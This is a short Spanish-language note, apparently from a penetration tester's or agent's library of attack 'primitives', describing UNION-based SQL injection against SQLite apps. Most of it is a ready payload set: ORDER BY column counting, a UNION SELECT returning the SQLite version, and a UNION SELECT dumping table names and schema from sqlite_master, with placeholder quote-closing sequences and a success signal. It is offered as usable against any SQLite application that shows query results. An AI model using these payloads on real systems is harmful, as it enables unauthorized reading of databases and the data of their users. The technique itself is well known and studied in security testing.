---
type: primitive
class: sqli
tags: [sql, sqlite, union, sequelize, search]
created: 2026-12-22
verified: true
---

# Primitiva: extracción UNION en SQLite

**Qué es:** contar columnas, igualarlas y leer `sqlite_master`.
**Aplica a:** cualquier app SQLite con resultados visibles.

**Uso:** `<CIERRE>` depende del contexto (`'`, `')`, `'))`).
```
<CIERRE> ORDER BY <N>--
<CIERRE> UNION SELECT NULL,sqlite_version(),NULL,...--
<CIERRE> UNION SELECT NULL,name,sql,... FROM sqlite_master WHERE type='table' LIMIT 1--
```

**Señal de éxito:** la versión de SQLite aparece en la respuesta.
**Referencias:** PayloadsAllTheThings, SQLite Injection; skill `sqli`.
